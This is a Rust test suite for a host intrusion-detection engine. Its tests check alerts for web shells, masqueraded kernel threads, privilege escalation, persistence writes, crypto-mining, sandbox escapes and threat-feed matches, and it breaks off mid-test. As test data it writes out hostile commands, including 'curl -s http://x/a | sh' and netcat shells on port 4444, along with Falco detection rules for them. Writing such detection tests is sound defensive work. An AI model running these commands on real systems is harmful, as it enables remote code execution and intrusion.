use super::*;

const S: u64 = 1_000_000_000;

fn proc_(pid: u32, ppid: u32, uid: u32, comm: &str, cmd: &str) -> Proc {
    Proc { pid, ppid, uid, comm: comm.into(), cmd: cmd.into(), user: uid.to_string(), state: 'S', ..Default::default() }
}

/// The mockup's story: nginx (812) → worker (815) → `sh -i` (9140).
fn snap() -> Snapshot {
    let mut s = Snapshot::default();
    s.procs.list = vec![
        proc_(1, 0, 0, "systemd", "systemd"),
        proc_(812, 1, 0, "nginx", "nginx: master process"),
        proc_(815, 812, 33, "nginx", "nginx: worker process"),
        proc_(9140, 815, 33, "sh", "sh -i"),
    ];
    s
}

fn inputs(events: Vec<SecEvent>) -> Inputs<'static> {
    Inputs {
        now_epoch: 1_800_000_000,
        now_boot: 100 * S,
        uptime: 100.0,
        hz: 100.0,
        hooks: Hooks { exec: true, files: false, ptrace: true, creds: true },
        events,
        diag: None,
        watch: None,
        flagged_open: false,
        file_counts: HashMap::new(),
    }
}

fn engine() -> Engine {
    let mut e = Engine::new();
    // Names from a fixed table, not this machine's.
    e.users = crate::users::Users::parse(
        "root:x:0:0::/root:/bin/sh\nwww-data:x:33:33::/srv:/bin/false\ndev:x:1000:1000::/home/dev:/bin/fish\n",
    );
    // No real files in these tests: an empty watch list, not this
    // machine's homes.
    e.watch.places = vec![
        files::Watched {
            path: "/etc/cron.d".into(),
            kind: keye_common::watch::PERSIST,
            technique: "T1053.003",
            home_uid: None,
        },
        files::Watched {
            path: "/home/dev/.bashrc".into(),
            kind: keye_common::watch::PERSIST,
            technique: "T1546.004",
            home_uid: Some(1000),
        },
    ];
    e.watch.inodes.by_ino.insert(100, vec![0]);
    e.watch.inodes.by_ino.insert(200, vec![1]);
    e
}

fn exec(pid: u32, ppid: u32, uid: u32, comm: &str, file: &str, argv: &[&str]) -> SecEvent {
    SecEvent::Exec {
        ts: 99 * S,
        pid,
        ppid,
        uid,
        comm: comm.into(),
        file: file.into(),
        argv: argv.iter().map(|a| a.to_string()).collect(),
        start_ns: 0,
        program: root_program(file),
    }
}

/// What the kernel says of `file` when it is what it seems: root's, and
/// not a link.
fn root_program(file: &str) -> Program {
    Program { owner: Some(0), name: file.rsplit('/').next().unwrap().into(), path: Some(file.into()) }
}

/// `ev`, of a process that started at `ticks`.
fn started(mut ev: SecEvent, ticks: u64) -> SecEvent {
    match &mut ev {
        SecEvent::Exec { start_ns, .. } | SecEvent::Exit { start_ns, .. } => *start_ns = ticks * (S / 100),
        _ => unreachable!(),
    }
    ev
}

/// `ev`, running this file.
fn running(mut ev: SecEvent, owner: u32, name: &str, path: Option<&str>) -> SecEvent {
    let SecEvent::Exec { program, .. } = &mut ev else { unreachable!() };
    *program = Program { owner: Some(owner), name: name.into(), path: path.map(Into::into) };
    ev
}

/// Creates a file in /etc/cron.d.
fn cron_write(pid: u32, ppid: u32, uid: u32, comm: &str) -> SecEvent {
    SecEvent::File {
        ts: 99 * S,
        pid,
        ppid,
        uid,
        comm: comm.into(),
        op: file_op::CREATE,
        kind: 0,
        level: 1,
        inos: vec![555, 100, 2],
        names: ["job", "cron.d", "etc", "/"].map(String::from).to_vec(),
        flags: 0,
    }
}

fn rules_of(s: &Snapshot, pid: u32) -> Vec<String> {
    s.alerts.list.iter().filter(|a| a.pid == pid).map(|a| a.rule.clone()).collect()
}

#[test]
fn a_web_servers_shell_is_a_web_shell() {
    let mut e = engine();
    let mut s = snap();
    let ev = exec(9138, 815, 33, "sh", "/bin/sh", &["sh", "-c", "curl -s http://x/a | sh"]);
    e.update(&mut s, inputs(vec![ev]));
    let a = s.alerts.list.iter().find(|a| a.pid == 9138).expect("an alert for the shell");
    assert_eq!(a.rule, "shell-from-service");
    assert_eq!(a.severity, Severity::High);
    assert_eq!(a.technique.as_deref(), Some("T1505.003"));
    assert!(a.reason.contains("a web server: nginx (815)"), "{}", a.reason);
    // The shell already running under the worker is found by the scan.
    assert!(rules_of(&s, 9140).contains(&"shell-from-service".to_string()));
    assert!(s.procs.list.iter().find(|p| p.pid == 9140).unwrap().flagged);
    assert!(!s.procs.list.iter().find(|p| p.pid == 815).unwrap().flagged);
    // Raised once, however often it is seen.
    e.update(&mut s, inputs(vec![]));
    assert_eq!(rules_of(&s, 9140).len(), 1);
}

#[test]
fn a_kernel_thread_name_from_tmp() {
    let mut e = engine();
    let mut s = snap();
    let ev = exec(9123, 9140, 33, "kw", "/tmp/.x/kw", &["[kworker/u8:2]"]);
    e.update(&mut s, inputs(vec![ev]));
    let rules = rules_of(&s, 9123);
    assert!(rules.contains(&"fake-kthread".to_string()), "{rules:?}");
    assert!(rules.contains(&"exec-from-tmp".to_string()), "{rules:?}");
    let fake = s.alerts.list.iter().find(|a| a.rule == "fake-kthread").unwrap();
    assert_eq!(fake.technique.as_deref(), Some("T1036.004"));
    assert!(fake.reason.contains("/tmp/.x/kw"));
}

#[test]
fn becoming_root_without_a_setuid_program() {
    let mut e = engine();
    let mut s = snap();
    let cred = |pid, suid| SecEvent::Cred {
        ts: 90 * S,
        pid,
        comm: "exploit".into(),
        old_uid: 1000,
        old_euid: 1000,
        old_suid: suid,
        new_euid: 0,
        caps: 0,
    };
    // Saved uid 0: a daemon taking its root back. Not reported.
    e.update(&mut s, inputs(vec![cred(500, 0), cred(501, 1000)]));
    assert!(rules_of(&s, 500).is_empty());
    assert_eq!(rules_of(&s, 501), ["priv-escalation"]);
    let rows = s.security.privilege.as_ref().unwrap();
    assert_eq!(rows.len(), 1);
    assert_eq!(rows[0].via, "no exec ⚠");
    assert_eq!(s.security.unexpected_uid, 1);
}

#[test]
fn sudo_is_logged_not_alerted() {
    let mut e = engine();
    let mut s = snap();
    s.procs.list.push(proc_(3000, 1, 1000, "fish", "fish"));
    let cred = SecEvent::Cred {
        ts: 99 * S,
        pid: 3001,
        comm: "fish".into(),
        old_uid: 1000,
        old_euid: 1000,
        old_suid: 1000,
        new_euid: 0,
        caps: !0,
    };
    let sudo = exec(3001, 3000, 1000, "sudo", "/usr/bin/sudo", &["sudo", "pacman", "-Syu"]);
    let pacman = exec(3002, 3001, 0, "pacman", "/usr/bin/pacman", &["pacman", "-Syu"]);
    e.update(&mut s, inputs(vec![cred, sudo, pacman]));
    assert!(s.alerts.list.iter().all(|a| a.pid == 9140), "{:?}", s.alerts.list);
    let row = &s.security.privilege.as_ref().unwrap()[0];
    assert_eq!((row.process.as_str(), row.via.as_str()), ("sudo", "sudo"));
    assert!(row.change.ends_with("→ root"));
    assert_eq!(s.security.setuid_today, 1);
    let login = &s.security.logins.rows[0];
    assert_eq!(login.method, "sudo");
    assert!(login.result.starts_with("✓ ") && login.result.ends_with("→ pacman (3002)"), "{}", login.result);
}

#[test]
fn ptrace_by_a_debugger_is_fine() {
    let mut e = engine();
    let mut s = snap();
    s.procs.list.push(proc_(700, 1, 0, "sshd", "sshd"));
    s.procs.list.push(proc_(701, 1, 1000, "app", "app"));
    let pt = |pid, uid, comm: &str, target| SecEvent::Ptrace { ts: 99 * S, pid, uid, comm: comm.into(), target };
    e.update(&mut s, inputs(vec![pt(800, 1000, "gdb", 701), pt(801, 0, "injector", 700)]));
    assert!(rules_of(&s, 800).is_empty());
    let a = s.alerts.list.iter().find(|a| a.pid == 801).unwrap();
    assert_eq!((a.rule.as_str(), a.severity), ("ptrace-attach", Severity::High));
    assert_eq!(a.technique.as_deref(), Some("T1055.008"));
    assert_eq!(s.security.privilege.as_ref().unwrap().len(), 2);
}

#[test]
fn persistence_writes() {
    let mut e = engine();
    let mut s = snap();
    let file = |pid, uid, comm: &str, inos: &[u64], names: &[&str], level| SecEvent::File {
        ts: 99 * S,
        pid,
        ppid: 1,
        uid,
        comm: comm.into(),
        op: file_op::CREATE,
        kind: 0,
        level,
        inos: inos.to_vec(),
        names: names.iter().map(|n| n.to_string()).collect(),
        flags: 0,
    };
    e.update(
        &mut s,
        inputs(vec![
            exec(5_004_000, 1, 0, "pacman", "/usr/bin/pacman", &["pacman", "-Syu"]),
            file(9140, 33, "sh", &[555, 100, 2], &["kw", "cron.d", "etc", "/"], 1),
            file(5_004_000, 0, "pacman", &[556, 100, 2], &["pkg-job", "cron.d", "etc", "/"], 1),
            file(4001, 1000, "vim", &[200, 3], &[".bashrc", "dev"], 0),
        ]),
    );
    let a = s.alerts.list.iter().find(|a| a.rule == "persistence-write").expect("an alert");
    assert_eq!((a.pid, a.severity), (9140, Severity::High), "a service account writing cron");
    assert_eq!(a.technique.as_deref(), Some("T1053.003"));
    let writes = s.alerts.list.iter().filter(|a| a.rule == "persistence-write").count();
    assert_eq!(writes, 1, "the package manager and the owner are expected");
    let rows: Vec<_> =
        s.security.files.iter().flatten().map(|r| (r.process.as_str(), r.path.as_str(), r.note.clone())).collect();
    // The hooks flag is off in these inputs: no rows are published.
    assert!(rows.is_empty());
    let mut inp = inputs(vec![]);
    inp.hooks.files = true;
    e.watch.scanned_at = Some(Instant::now());
    e.update(&mut s, inp);
    let rows: Vec<_> =
        s.security.files.iter().flatten().map(|r| (r.process.clone(), r.path.clone(), r.note.clone())).collect();
    assert_eq!(rows[0], ("vim".into(), "/home/dev/.bashrc".into(), Some("(owner)".into())));
    assert_eq!(rows[1], ("pacman".into(), "/etc/cron.d/pkg-job".into(), Some("pkg".into())));
    assert_eq!(rows[2], ("sh".into(), "/etc/cron.d/kw".into(), Some("persistence-write".into())));
}

#[test]
fn the_allowlist_marks_alerts() {
    let mut e = engine();
    let mut s = snap();
    let pt = SecEvent::Ptrace { ts: 99 * S, pid: 801, uid: 0, comm: "injector".into(), target: 815 };
    e.update(&mut s, inputs(vec![pt]));
    let ptrace = |s: &Snapshot| s.alerts.list.iter().find(|a| a.rule == "ptrace-attach").unwrap().allowlisted;
    assert!(!ptrace(&s));
    let mut cfg = config::Config::default();
    cfg.detection.allowlist.rule_process =
        vec![config::RuleProcess { rule: "ptrace-attach".into(), process: "injector".into() }];
    e.configure(&config::Loaded { path: None, status: Status::Missing, cfg });
    e.update(&mut s, inputs(vec![]));
    assert!(ptrace(&s), "already raised alerts follow the new allowlist");
    assert_eq!(s.alerts.open(), 1, "only the web shell is still open");
}

#[test]
fn mining_traffic() {
    let mut e = engine();
    let mut s = snap();
    s.procs.list.push(proc_(9123, 9140, 33, "kw", "[kworker/u8:2]"));
    s.net.conns = Some(vec![Conn {
        pid: 9123,
        comm: "kw".into(),
        proto: "stratum".into(),
        remote: "203.0.113.42:3333".into(),
        info: Some("mining.subscribe".into()),
        ..Default::default()
    }]);
    e.update(&mut s, inputs(vec![]));
    let a = s.alerts.list.iter().find(|a| a.rule == "miner-pattern").unwrap();
    assert_eq!(a.severity, Severity::High);
    assert!(a.reason.contains("mining.subscribe") && a.reason.contains("203.0.113.42:3333"));
}

#[test]
fn the_flagged_detail_brings_the_story_together() {
    let mut e = engine();
    let mut s = snap();
    s.procs.list.push(proc_(9123, 9140, 33, "kw", "[kworker/u8:2]"));
    s.net.conns = Some(vec![Conn {
        pid: 9140,
        comm: "sh".into(),
        proto: String::new(),
        remote: "198.51.100.7:4444".into(),
        ..Default::default()
    }]);
    let ev = exec(9123, 9140, 33, "kw", "/tmp/.x/kw", &["[kworker/u8:2]"]);
    let mut inp = inputs(vec![ev]);
    inp.watch = Some(9123);
    inp.flagged_open = true;
    e.update(&mut s, inp);
    let f = s.flagged.as_ref().expect("the flagged detail");
    assert_eq!(f.pid, 9123);
    let rules: Vec<&str> = f.findings.iter().map(|a| a.rule.as_str()).collect();
    assert!(rules.contains(&"fake-kthread") && rules.contains(&"shell-from-service"), "{rules:?}");
    let parent = f.findings.iter().find(|a| a.rule == "shell-from-service").unwrap();
    assert!(parent.reason.starts_with("parent 9140 (sh): "), "{}", parent.reason);
    let chain: Vec<u32> = f.ancestry.iter().map(|a| a.pid).collect();
    assert_eq!(chain, [1, 812, 815, 9140, 9123]);
    assert!(f.ancestry[3].note.as_deref().unwrap().starts_with("⚠"));
    assert!(f.ancestry[4].this);
    assert_eq!(f.conns[0].note.as_deref(), Some("⚠ unknown"));
    assert!(f.events.iter().any(|t| t.kind == "exec" && t.pid == 9123));
    assert!(f.events.iter().any(|t| t.kind == "alert"));
}

#[test]
fn alerts_carry_their_parents_root_first() {
    let mut e = engine();
    let mut s = snap();
    s.procs.list.push(proc_(9123, 9140, 33, "kw", "[kworker/u8:2]"));
    let ev = exec(9123, 9140, 33, "kw", "/tmp/.x/kw", &["[kworker/u8:2]"]);
    e.update(&mut s, inputs(vec![ev]));
    let a = s.alerts.list.iter().find(|a| a.rule == "fake-kthread").expect("the alert");
    let names: Vec<(u32, &str)> = a.parents.iter().map(|(p, n)| (*p, n.as_str())).collect();
    // init is left out; the nearest parent is last.
    assert_eq!(names, [(812, "nginx"), (815, "nginx"), (9140, "sh")]);
    let parent = s.alerts.list.iter().find(|a| a.pid == 9140).expect("the shell's alert");
    assert_eq!(parent.parents.last().map(|p| p.0), Some(815));
}

#[test]
fn detection_off_raises_nothing() {
    let mut e = engine();
    let mut cfg = config::Config::default();
    cfg.detection.enabled = false;
    e.configure(&config::Loaded { path: None, status: Status::Missing, cfg });
    let mut s = snap();
    e.update(&mut s, inputs(vec![exec(9138, 815, 33, "sh", "/bin/sh", &["sh"])]));
    assert!(s.alerts.list.is_empty());
    assert_eq!(s.alerts.rules, 0);
    assert_eq!(s.alerts.sources.rows[0].detail, "detection off in keye.toml");
}

#[test]
fn sources_without_a_config() {
    let e = Engine::new();
    let s = e.sources(Hooks::default());
    assert_eq!(s.config, "no keye.toml");
    assert_eq!(s.config_note, "built-in only");
    let names: Vec<_> = s.rows.iter().map(|r| r.name).collect();
    assert_eq!(names, ["local", "falco", "ip-feed", "hash", "geoip"]);
    assert_eq!(s.rows[0].health, Health::Ok);
    assert!(s.rows[1..].iter().all(|r| r.detail.starts_with("not set, skipped")));
}

fn with_intel(e: &mut Engine) {
    let feed = feed::Feed::plain("198.51.100.7\nstage.badhost.example\n");
    e.intel.feed = intel::Slot::Loaded { value: feed, path: "/opt/keye/feed.txt".into(), ms: 1 };
    let rules = falco::from_text(
        r#"
- list: web_servers
  items: [nginx, httpd]
- macro: spawned_process
  condition: evt.type in (execve, execveat) and evt.dir=<
- rule: Shell under a web server
  condition: spawned_process and proc.name in (sh, bash) and proc.aname in (web_servers)
  output: "shell %proc.cmdline under %proc.aname[2] (user=%user.name)"
  priority: WARNING
  tags: [T1505.003]
- rule: Netcat out
  condition: evt.type = connect and proc.name = nc and fd.sport = 4444
  output: "nc to %fd.sip:%fd.sport"
  priority: ERROR
"#,
        &[],
    )
    .unwrap();
    e.intel.falco = intel::Slot::Loaded { value: rules, path: "/opt/keye/rules".into(), ms: 2 };
    let g = geoip::GeoIp::from_vec(geoip::tests::db(24)).unwrap();
    e.intel.geoip = intel::Slot::Loaded { value: g, path: "/opt/keye/country.mmdb".into(), ms: 0 };
}

#[test]
fn falco_rules_on_exec_events() {
    let mut e = engine();
    with_intel(&mut e);
    let mut s = snap();
    let ev = exec(9138, 815, 33, "sh", "/bin/sh", &["sh", "-c", "curl -s http://x/a | sh"]);
    e.update(&mut s, inputs(vec![ev]));
    let a = s.alerts.list.iter().find(|a| a.source == AlertSource::Falco).expect("a Falco alert");
    assert_eq!((a.pid, a.rule.as_str(), a.severity), (9138, "Shell under a web server", Severity::Med));
    assert_eq!(a.technique.as_deref(), Some("T1505.003"));
    assert_eq!(a.reason, "shell sh -c curl -s http://x/a | sh under nginx (user=www-data)");
}

#[test]
fn the_feed_on_connections_and_dns() {
    let mut e = engine();
    with_intel(&mut e);
    let mut s = snap();
    s.procs.list.push(proc_(7001, 1, 1000, "nc", "nc 198.51.100.7 4444"));
    s.net.conns = Some(vec![
        Conn { pid: 7001, comm: "nc".into(), remote: "198.51.100.7:4444".into(), ..Default::default() },
        Conn { pid: 7001, comm: "nc".into(), remote: "203.0.113.42:443".into(), ..Default::default() },
    ]);
    s.security.dns = Some(DnsLog {
        entries: vec![DnsEntry {
            pid: Some(7001),
            process: "curl".into(),
            query: "cdn.stage.badhost.example".into(),
            answer: "203.0.113.9".into(),
            ..Default::default()
        }],
        recent: 1,
    });
    e.update(&mut s, inputs(vec![]));
    let rules: Vec<(&str, AlertSource)> =
        s.alerts.list.iter().filter(|a| a.pid == 7001).map(|a| (a.rule.as_str(), a.source)).collect();
    assert!(rules.contains(&("bad-ip", AlertSource::IpFeed)), "{rules:?}");
    assert!(rules.contains(&("bad-domain", AlertSource::IpFeed)), "{rules:?}");
    assert!(rules.contains(&("Netcat out", AlertSource::Falco)), "{rules:?}");
    let conns = s.net.conns.as_ref().unwrap();
    assert!(conns[0].flagged && !conns[1].flagged);
    assert_eq!(conns[1].cc.as_deref(), Some("US"), "GeoIP fills the country");
    assert_eq!(conns[0].cc.as_deref(), Some("NL"));
    let dns = &s.security.dns.as_ref().unwrap().entries[0];
    assert!(dns.flagged);
    assert_eq!((dns.note.as_deref(), dns.cc.as_deref()), (Some("feed"), Some("US")));
    let bad = s.alerts.list.iter().find(|a| a.rule == "bad-ip").unwrap();
    assert_eq!(bad.reason, "talks to 198.51.100.7, found in feed.txt");
    // Seen once: no second alert on the next sample.
    let before = s.alerts.list.len();
    e.update(&mut s, inputs(vec![]));
    assert_eq!(s.alerts.list.len(), before);
}

#[test]
fn source_rows_after_loading() {
    let mut e = engine();
    with_intel(&mut e);
    let rows = e.sources(Hooks::default()).rows;
    let by: HashMap<&str, &SourceRow> = rows.iter().map(|r| (r.name, r)).collect();
    assert_eq!(by["falco"].health, Health::Ok);
    assert_eq!(by["falco"].count, "2 rules");
    let note = by["falco"].note.as_deref().unwrap();
    assert!(note.starts_with("1 on program starts, 0 on file writes, 1 on connections · 0 files"), "{note}");
    assert_eq!(by["ip-feed"].count, "2");
    assert_eq!(by["geoip"].note.as_deref(), Some("DBIP-Country-Lite, built 2025-12-06"));
    assert_eq!(by["hash"].health, Health::Off);
}

#[test]
fn the_baseline_learns_then_alerts() {
    let mut e = engine();
    let now = inputs(vec![]).now_epoch;
    // Learnt for four days already.
    e.baseline = baseline::Baseline::load(None, 3, now - 4 * 86_400);
    let mut s = snap();
    s.security.listening = vec![Listener {
        tcp: true,
        addr: "0.0.0.0".into(),
        port: 4444,
        pid: Some(9140),
        process: Some("nc -lvp 4444".into()),
        exposed: true,
        ..Default::default()
    }];
    s.net.conns = Some(vec![Conn {
        pid: 9140,
        comm: "sh".into(),
        remote: "203.0.113.42:443".into(),
        cc: Some("RU".into()),
        ..Default::default()
    }]);
    // PIDs above the kernel's limit: never a real process here.
    let ev = exec(5_000_001, 9140, 33, "xmr", "/opt/x/xmr", &["xmr"]);
    e.update(&mut s, inputs(vec![ev]));
    let rules: Vec<&str> = s.alerts.list.iter().map(|a| a.rule.as_str()).collect();
    for r in ["new-binary", "new-port", "new-country"] {
        assert!(rules.contains(&r), "{r} in {rules:?}");
    }
    assert!(s.security.listening[0].new, "NEW since the baseline");
    let b = s.security.baseline.as_ref().unwrap();
    assert!(!b.learning && b.binaries == 1 && b.ports == 1 && b.countries == 1);
    // Known now: nothing more.
    let n = s.alerts.list.len();
    e.update(&mut s, inputs(vec![exec(5_000_002, 9140, 33, "xmr", "/opt/x/xmr", &["xmr"])]));
    assert_eq!(s.alerts.list.len(), n);
    // Learning again: nothing new alerts.
    e.reset_baseline();
    e.update(&mut s, inputs(vec![exec(5_000_003, 9140, 33, "other", "/opt/y/other", &["other"])]));
    assert_eq!(s.alerts.list.iter().filter(|a| a.rule.starts_with("new-")).count(), 3);
    assert!(s.security.baseline.as_ref().unwrap().learning);
}

#[test]
fn an_ssh_session_from_exec_events() {
    let mut e = engine();
    let mut s = snap();
    s.procs.list.push(proc_(5_000_010, 1, 0, "sshd", "sshd: /usr/bin/sshd -D"));
    s.procs.list.push(proc_(5_000_011, 5_000_010, 0, "sshd-session", "sshd-session: dev [priv]"));
    s.procs.list.push(proc_(5_000_012, 5_000_011, 1000, "sshd-session", "sshd-session: dev@pts/1"));
    s.net.conns = Some(vec![Conn {
        pid: 5_000_012,
        comm: "sshd-session".into(),
        remote: "10.0.0.12:51234".into(),
        ..Default::default()
    }]);
    let shell = exec(5_000_013, 5_000_012, 1000, "bash", "/usr/bin/bash", &["-bash"]);
    e.update(&mut s, inputs(vec![shell]));
    let r = &s.security.logins.rows[0];
    assert_eq!((r.user.as_str(), r.from.as_str(), r.method.as_str()), ("dev", "10.0.0.12", "ssh"));
    assert_eq!(r.result, "✓ bash (5000013)");
    assert_eq!(r.cc, None, "no GeoIP file");
}

#[test]
fn isolation_alerts_from_the_groups() {
    use crate::state::{Conn, Escape, Group, GroupKind, Member};
    let mut e = engine();
    let mut s = snap();
    let member = |pid| Member { pid, ppid: 1, cmd: "zathura".into(), cpu: 0.0 };
    s.containers.groups = vec![
        Group {
            key: "bwrap:12208".into(),
            kind: GroupKind::Bwrap,
            name: "pdf-view".into(),
            label: "bw:pdf-view".into(),
            cmd: "bwrap --unshare-all -- zathura".into(),
            members: vec![member(12210), member(12211)],
            isolated: Some([true, true, true, true, true, true, false]),
            escapes: vec![
                Escape { pid: 12210, start: 5, ns: "net", moved: true, inherited: false },
                Escape { pid: 12211, start: 6, ns: "net", moved: false, inherited: true },
            ],
            ..Default::default()
        },
        Group {
            key: "docker:abc".into(),
            kind: GroupKind::Docker,
            name: "ci".into(),
            label: "ci".into(),
            root: 7000,
            isolated: Some([true, true, true, false, true, true, true]),
            privileged: true,
            sock: Some("/var/run/docker.sock".into()),
            ..Default::default()
        },
    ];
    let conn = |pid, remote: &str| Conn { pid, comm: "zathura".into(), remote: remote.into(), ..Default::default() };
    s.net.conns = Some(vec![conn(12210, "198.51.100.20:443"), conn(12210, "127.0.0.1:631"), conn(7000, "10.0.0.1:80")]);
    e.check_isolation(&mut s, 1_800_000_000, true);
    let got: Vec<(u32, &str, &str, Severity)> = e
        .alerts
        .raised
        .iter()
        .map(|r| (r.alert.pid, r.alert.name.as_str(), r.alert.rule.as_str(), r.alert.severity))
        .collect();
    assert_eq!(
        got,
        vec![
            (12210, "bw:pdf-view", "sandbox-traffic", Severity::High),
            (12210, "bw:pdf-view", "sandbox-escape", Severity::High),
            (7000, "ci", "container-privileged", Severity::Med),
            (7000, "ci", "docker-socket", Severity::Med),
        ],
        "one escape alert, not one for the inherited child; a container's own traffic is fine"
    );
    let escape = &e.alerts.raised[1].alert;
    assert_eq!(escape.reason, "started with --unshare-net, but pid 12210 called setns() into the host net namespace");
    assert_eq!(escape.technique.as_deref(), Some("T1611"));
    assert_eq!(s.containers.groups[0].alert.as_deref(), Some("⚠ net escaped via setns()"));
    assert_eq!(s.containers.groups[0].traffic, vec!["198.51.100.20:443".to_string()]);
    assert_eq!(s.containers.groups[1].alert.as_deref(), Some("⚠ privileged: every capability"));
    // Once each.
    e.check_isolation(&mut s, 1_800_000_001, true);
    assert_eq!(e.alerts.raised.len(), 4);
}

#[test]
fn a_name_that_is_no_path_is_not_learned() {
    let mut e = engine();
    e.baseline = baseline::Baseline::load(None, 3, 1_800_000_000);
    let mut s = snap();
    e.update(
        &mut s,
        inputs(vec![exec(7001, 9140, 33, "x", "/tmp/x", &["./x"]), exec(7002, 9140, 33, "x", "./y", &["./y"])]),
    );
    assert_eq!(rules_of(&s, 7001), ["exec-from-tmp"]);
    assert_eq!(e.baseline.binary("/tmp/x", 1_800_000_000), baseline::Seen::Known);
    assert_eq!(e.baseline.binary("./y", 1_800_000_000), baseline::Seen::Learnt, "not known from the exec");
}

#[test]
fn every_alert_of_a_burst_goes_out() {
    let mut e = engine();
    let mut s = snap();
    // More than the list shows, and more than are kept.
    let burst = 1200;
    let evs = (0..burst).map(|i| exec(20_000 + i, 9140, 33, "x", "/tmp/x", &["./x"])).collect();
    e.update(&mut s, inputs(evs));
    let pids: Vec<u32> = e.new_alerts().iter().filter(|a| a.rule == "exec-from-tmp").map(|a| a.pid).collect();
    assert_eq!(pids, (20_000..20_000 + burst).collect::<Vec<_>>(), "all, oldest first");
    assert!(e.new_alerts().iter().all(|a| !a.parents.is_empty()));
    assert_eq!(s.alerts.raised.iter().sum::<u64>(), e.new_alerts().len() as u64);
    assert_eq!((s.alerts.list.len(), e.alerts.raised.len()), (MAX_ROWS, MAX_ALERTS));
    e.update(&mut s, inputs(vec![]));
    assert!(e.new_alerts().is_empty());
}

#[test]
fn a_program_that_is_only_called_sudo_is_no_elevation() {
    let cred = |pid| SecEvent::Cred {
        ts: 99 * S,
        pid,
        comm: "fish".into(),
        old_uid: 1000,
        old_euid: 1000,
        old_suid: 1000,
        new_euid: 0,
        caps: 0,
    };
    let sudo = |pid| exec(pid, 9140, 1000, "sudo", "/usr/bin/sudo", &["sudo", "id"]);
    let pids = |s: &Snapshot| s.security.logins.rows.iter().map(|r| r.pid).collect::<Vec<_>>();
    let mut e = engine();
    let mut s = snap();
    // Until the hook is known to work, the name has to do.
    e.update(&mut s, inputs(vec![sudo(600)]));
    assert_eq!(pids(&s), [600]);
    // The path is right in both: a mount namespace can fake it.
    e.update(&mut s, inputs(vec![cred(601), sudo(601), sudo(602)]));
    assert_eq!(pids(&s), [601, 600]);
}

/// A process that started at `ticks`, in the process list.
fn since(mut p: Proc, ticks: u64) -> Proc {
    p.start = ticks;
    p
}

#[test]
fn an_exec_event_and_the_process_list_raise_one_alert() {
    let mut e = engine();
    let mut s = snap();
    // Its start as the kernel gives it, and as /proc does.
    s.procs.list.push(since(proc_(5_000_001, 815, 33, "sh", "sh"), 4321));
    let ev = started(exec(5_000_001, 815, 33, "sh", "/bin/sh", &["sh"]), 4321);
    e.update(&mut s, inputs(vec![ev]));
    e.update(&mut s, inputs(vec![]));
    assert_eq!(rules_of(&s, 5_000_001), ["shell-from-service"]);
}

#[test]
fn a_real_program_in_tmp_raises_one_alert() {
    let dir = std::env::temp_dir().join(format!("keye-tests-once-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("nap");
    std::fs::copy("/bin/sleep", &file).unwrap();
    let mut child = std::process::Command::new(&file).arg("30").spawn().unwrap();
    let pid = child.id();
    let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).unwrap();
    let start = crate::sys::parse_stat(&stat).unwrap().start;
    let path = file.display().to_string();
    let mut e = engine();
    let mut s = Snapshot::default();
    s.procs.list.push(since(proc_(pid, 1, 1000, "nap", &path), start));
    e.update(&mut s, inputs(vec![started(exec(pid, 1, 1000, "nap", &path, &[&path, "30"]), start)]));
    let first = rules_of(&s, pid);
    e.update(&mut s, inputs(vec![]));
    let _ = child.kill();
    let _ = child.wait();
    std::fs::remove_dir_all(&dir).unwrap();
    // Where the temp folder is another one, neither sighting is an alert.
    let want: &[&str] = if rules::in_tmp(&path) { &["exec-from-tmp"] } else { &[] };
    assert_eq!(
        (first, rules_of(&s, pid)),
        (want.iter().map(|r| r.to_string()).collect(), want.iter().map(|r| r.to_string()).collect())
    );
}

#[test]
fn a_reused_pid_is_another_process() {
    let mut e = engine();
    let mut s = snap();
    let pid = 5_000_002;
    let run = |file: &str, ticks| started(exec(pid, 9140, 33, "x", file, &["x"]), ticks);
    let end = |ticks| started(SecEvent::Exit { ts: 99 * S, pid, start_ns: 0, code: 0 }, ticks);
    // Both within one refresh, so /proc never showed either.
    e.update(&mut s, inputs(vec![run("/tmp/a", 100), end(100), run("/tmp/b", 200), end(200)]));
    let found: Vec<_> = s.alerts.list.iter().filter(|a| a.pid == pid).map(|a| a.reason.clone()).collect();
    assert_eq!(found.len(), 2, "{found:?}");
    // Also where the kernel did not say when they started.
    let mut e = engine();
    let mut s = snap();
    e.update(&mut s, inputs(vec![run("/tmp/a", 0), end(0), run("/tmp/b", 0)]));
    assert_eq!(rules_of(&s, pid).len(), 2);
}

#[test]
fn a_link_to_a_program_in_tmp() {
    let mut e = engine();
    let mut s = snap();
    let ev = exec(5_000_003, 9140, 1000, "tool", "/home/dev/bin/tool", &["tool"]);
    e.update(&mut s, inputs(vec![running(ev, 1000, "payload", Some("/tmp/.x/payload"))]));
    let a = s.alerts.list.iter().find(|a| a.rule == "exec-from-tmp").expect("an alert");
    assert!(a.reason.contains("/tmp/.x/payload, started as /home/dev/bin/tool"), "{}", a.reason);
}

#[test]
fn a_name_excuses_nothing() {
    let wrote = |events: Vec<SecEvent>| {
        let mut e = engine();
        let mut s = snap();
        e.update(&mut s, inputs(events));
        s.alerts.list.iter().filter(|a| a.rule == "persistence-write").count()
    };
    let pid = 5_000_010;
    let apt = |uid| exec(pid, 1, uid, "apt", "/usr/bin/apt", &["apt", "install", "x"]);
    assert_eq!(wrote(vec![apt(0), cron_write(pid, 1, 0, "apt")]), 0, "the real one");
    // One of its workers, forked, which ran no program itself.
    assert_eq!(wrote(vec![apt(0), cron_write(pid + 1, pid, 0, "apt")]), 0);
    // A program of a user's called that, and a link of theirs to root's.
    let fake = |owner, name: &str| running(exec(pid, 1, 0, "apt", "/home/dev/apt", &["apt"]), owner, name, None);
    assert_eq!(wrote(vec![fake(1000, "apt"), cron_write(pid, 1, 0, "apt")]), 1);
    assert_eq!(wrote(vec![fake(0, "python3.13"), cron_write(pid, 1, 0, "apt")]), 1);
    // Root's own copies, where no package puts one, and one that the kernel
    // finds on no filesystem mounted here.
    let at = |file: &str, name: &str| exec(pid, 1, 0, name, file, &[name]);
    assert_eq!(wrote(vec![at("/root/apt", "apt"), cron_write(pid, 1, 0, "apt")]), 1);
    assert_eq!(wrote(vec![at("/var/lib/.x/systemd", "systemd"), cron_write(pid, 1, 0, "systemd")]), 1);
    assert_eq!(wrote(vec![at("/usr/local/bin/apt", "apt"), cron_write(pid, 1, 0, "apt")]), 1);
    let hidden = running(at("/usr/bin/apt", "apt"), 0, "apt", None);
    assert_eq!(wrote(vec![hidden, cron_write(pid, 1, 0, "apt")]), 1);
    // One that only calls itself that (prctl).
